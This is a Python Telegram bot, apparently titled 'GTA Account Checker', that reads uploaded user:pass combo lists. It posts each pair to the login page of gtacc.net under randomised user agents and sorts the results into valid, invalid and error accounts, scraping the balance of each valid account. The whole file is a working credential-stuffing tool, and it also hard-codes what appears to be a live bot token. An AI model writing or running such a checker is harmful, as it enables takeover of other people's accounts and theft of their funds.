import requests
import re
import threading
import time
from user_agent import generate_user_agent
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, CallbackQueryHandler, MessageHandler, filters, ContextTypes

# Bot Configuration
BOT_TOKEN = "7909259797:AAHXMyXFR8nwAplgxrwMgLTLJuZLmMmDoDo"
OWNER_ID = 6935662727

# Global variables for checking process
checking_active = False
stop_checking = False
current_stats = {"valid": 0, "invalid": 0, "error": 0, "total": 0, "checked": 0}

async def check_owner(update: Update) -> bool:
    """Check if user is the owner"""
    user_id = update.effective_user.id
    if user_id != OWNER_ID:
        await update.message.reply_text("⛔ Access Denied! This bot is only for authorized users.")
        return False
    return True

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Start command handler"""
    if not await check_owner(update):
        return
    
    welcome_msg = """
🤖 **GTA Account Checker Bot**

Commands:
/txt - Send a txt file with user:pass format (line by line)
/stop - Stop ongoing checking process
/stats - View current checking statistics

**Created by:** @Was_Done
    """
    await update.message.reply_text(welcome_msg, parse_mode='Markdown')

def check_account(user, pasw):
    """Check single account credentials"""
    try:
        ua = generate_user_agent()
        h = {'user-agent': ua}
        d = {'username': user, 'password': pasw}
        
        r1 = requests.post('https://gtacc.net/index.php', headers=h, data=d, timeout=10)
        html = r1.text
        
        if "Add Balance" in html:
            balance = re.search(r'Balance:\s*([\d.]+)\$', html)
            if balance:
                bal = balance.group(1)
                return "valid", f"✅ **Valid** | User: `{user}` | Pass: `{pasw}` | Balance: ${bal}"
            else:
                return "valid", f"✅ **Valid** | User: `{user}` | Pass: `{pasw}` | Balance: N/A"
        else:
            alert = re.search(r'<div class="alert alert-danger">.*?<span>(.*?)</span>', html, re.DOTALL)
            if alert:
                alert_msg = alert.group(1).strip()
                return "invalid", f"❌ **Invalid** | User: `{user}` | Reason: {alert_msg}"
            else:
                return "invalid", f"❌ **Invalid** | User: `{user}` | Unknown Response"
    except Exception as e:
        return "error", f"⚠️ **Error** | User: `{user}` | Error: {str(e)}"

async def process_accounts(update: Update, context: ContextTypes.DEFAULT_TYPE, accounts):
    """Process multiple accounts"""
    global checking_active, stop_checking, current_stats
    
    checking_active = True
    stop_checking = False
    current_stats = {"valid": 0, "invalid": 0, "error": 0, "total": len(accounts), "checked": 0}
    
    # Send initial status message with control buttons
    keyboard = [
        [
            InlineKeyboardButton("✅ Valid (0)", callback_data="show_valid"),
            InlineKeyboardButton("❌ Invalid (0)", callback_data="show_invalid")
        ],
        [
            InlineKeyboardButton("⚠️ Error (0)", callback_data="show_error"),
            InlineKeyboardButton("🛑 Stop", callback_data="stop_check")
        ]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    status_msg = await update.message.reply_text(
        f"🔄 **Checking Started**\nTotal Accounts: {len(accounts)}\nProgress: 0/{len(accounts)}",
        reply_markup=reply_markup,
        parse_mode='Markdown'
    )
    
    valid_accounts = []
    invalid_accounts = []
    error_accounts = []
    
    for i, line in enumerate(accounts):
        if stop_checking:
            await status_msg.edit_text(
                f"🛑 **Checking Stopped by User**\n\n"
                f"Checked: {i}/{len(accounts)}\n"
                f"✅ Valid: {current_stats['valid']}\n"
                f"❌ Invalid: {current_stats['invalid']}\n"
                f"⚠️ Error: {current_stats['error']}",
                parse_mode='Markdown'
            )
            break
        
        if ':' in line:
            user, pasw = line.split(':', 1)
            status, result = check_account(user.strip(), pasw.strip())
            
            if status == "valid":
                current_stats["valid"] += 1
                valid_accounts.append(result)
            elif status == "invalid":
                current_stats["invalid"] += 1
                invalid_accounts.append(result)
            else:
                current_stats["error"] += 1
                error_accounts.append(result)
            
            current_stats["checked"] = i + 1
            
            # Update status message every 5 accounts
            if (i + 1) % 5 == 0 or (i + 1) == len(accounts):
                keyboard = [
                    [
                        InlineKeyboardButton(f"✅ Valid ({current_stats['valid']})", callback_data="show_valid"),
                        InlineKeyboardButton(f"❌ Invalid ({current_stats['invalid']})", callback_data="show_invalid")
                    ],
                    [
                        InlineKeyboardButton(f"⚠️ Error ({current_stats['error']})", callback_data="show_error"),
                        InlineKeyboardButton("🛑 Stop", callback_data="stop_check")
                    ]
                ]
                reply_markup = InlineKeyboardMarkup(keyboard)
                
                await status_msg.edit_text(
                    f"🔄 **Checking in Progress**\n"
                    f"Progress: {i+1}/{len(accounts)}\n\n"
                    f"✅ Valid: {current_stats['valid']}\n"
                    f"❌ Invalid: {current_stats['invalid']}\n"
                    f"⚠️ Error: {current_stats['error']}",
                    reply_markup=reply_markup,
                    parse_mode='Markdown'
                )
    
    # Store results in context for later retrieval
    context.user_data['valid_accounts'] = valid_accounts
    context.user_data['invalid_accounts'] = invalid_accounts
    context.user_data['error_accounts'] = error_accounts
    
    # Final summary
    if not stop_checking:
        keyboard = [
            [
                InlineKeyboardButton(f"✅ Valid ({current_stats['valid']})", callback_data="show_valid"),
                InlineKeyboardButton(f"❌ Invalid ({current_stats['invalid']})", callback_data="show_invalid")
            ],
            [
                InlineKeyboardButton(f"⚠️ Error ({current_stats['error']})", callback_data="show_error")
            ]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await status_msg.edit_text(
            f"✨ **Checking Completed**\n\n"
            f"Total Checked: {current_stats['checked']}/{len(accounts)}\n"
            f"✅ Valid: {current_stats['valid']}\n"
            f"❌ Invalid: {current_stats['invalid']}\n"
            f"⚠️ Error: {current_stats['error']}",
            reply_markup=reply_markup,
            parse_mode='Markdown'
        )
    
    checking_active = False

async def txt_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle txt file upload"""
    if not await check_owner(update):
        return
    
    global checking_active
    
    if checking_active:
        await update.message.reply_text("⏳ Another checking process is already running. Please wait or /stop it.")
        return
    
    await update.message.reply_text("📁 Please send the txt file with user:pass format (one per line)")

async def handle_document(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle document upload"""
    if not await check_owner(update):
        return
    
    if update.message.document.mime_type != 'text/plain':
        await update.message.reply_text("❌ Please send a valid .txt file")
        return
    
    # Download file
    file = await context.bot.get_file(update.message.document.file_id)
    file_content = await file.download_as_bytearray()
    
    try:
        content = file_content.decode('utf-8')
        lines = [line.strip() for line in content.split('\n') if line.strip() and ':' in line]
        
        if not lines:
            await update.message.reply_text("❌ No valid user:pass combinations found in the file")
            return
        
        await update.message.reply_text(f"📋 Found {len(lines)} accounts. Starting check...")
        
        # Process accounts in a separate thread to avoid blocking
        threading.Thread(target=lambda: context.application.create_task(
            process_accounts(update, context, lines)
        )).start()
        
    except Exception as e:
        await update.message.reply_text(f"❌ Error reading file: {str(e)}")

async def button_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle button callbacks"""
    query = update.callback_query
    await query.answer()
    
    if query.from_user.id != OWNER_ID:
        await query.answer("⛔ Access Denied!", show_alert=True)
        return
    
    if query.data == "stop_check":
        global stop_checking
        stop_checking = True
        await query.answer("🛑 Stopping check process...", show_alert=True)
    
    elif query.data == "show_valid":
        valid = context.user_data.get('valid_accounts', [])
        if valid:
            msg = "✅ **Valid Accounts:**\n\n" + "\n".join(valid[:10])
            if len(valid) > 10:
                msg += f"\n\n... and {len(valid)-10} more"
        else:
            msg = "No valid accounts found yet."
        await query.message.reply_text(msg, parse_mode='Markdown')
    
    elif query.data == "show_invalid":
        invalid = context.user_data.get('invalid_accounts', [])
        if invalid:
            msg = "❌ **Invalid Accounts:**\n\n" + "\n".join(invalid[:10])
            if len(invalid) > 10:
                msg += f"\n\n... and {len(invalid)-10} more"
        else:
            msg = "No invalid accounts found yet."
        await query.message.reply_text(msg, parse_mode='Markdown')
    
    elif query.data == "show_error":
        errors = context.user_data.get('error_accounts', [])
        if errors:
            msg = "⚠️ **Error Accounts:**\n\n" + "\n".join(errors[:10])
            if len(errors) > 10:
                msg += f"\n\n... and {len(errors)-10} more"
        else:
            msg = "No error accounts found yet."
        await query.message.reply_text(msg, parse_mode='Markdown')

async def stop_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Stop the checking process"""
    if not await check_owner(update):
        return
    
    global stop_checking, checking_active
    if checking_active:
        stop_checking = True
        await update.message.reply_text("🛑 Stopping the checking process...")
    else:
        await update.message.reply_text("❌ No active checking process to stop.")

async def stats_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Show current statistics"""
    if not await check_owner(update):
        return
    
    global current_stats, checking_active
    if checking_active:
        msg = f"""📊 **Current Statistics**
        
Status: 🔄 Active
Progress: {current_stats['checked']}/{current_stats['total']}
✅ Valid: {current_stats['valid']}
❌ Invalid: {current_stats['invalid']}
⚠️ Error: {current_stats['error']}
"""
    else:
        msg = "📊 No active checking process."
    
    await update.message.reply_text(msg, parse_mode='Markdown')

def main():
    """Main function to run the bot"""
    app = Application.builder().token(BOT_TOKEN).build()
    
    # Command handlers
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("txt", txt_handler))
    app.add_handler(CommandHandler("stop", stop_command))
    app.add_handler(CommandHandler("stats", stats_command))
    
    # Document handler
    app.add_handler(MessageHandler(filters.Document.ALL, handle_document))
    
    # Callback query handler
    app.add_handler(CallbackQueryHandler(button_callback))
    
    print("Bot started! @Was_Done")
    app.run_polling()

if __name__ == "__main__":
    main()
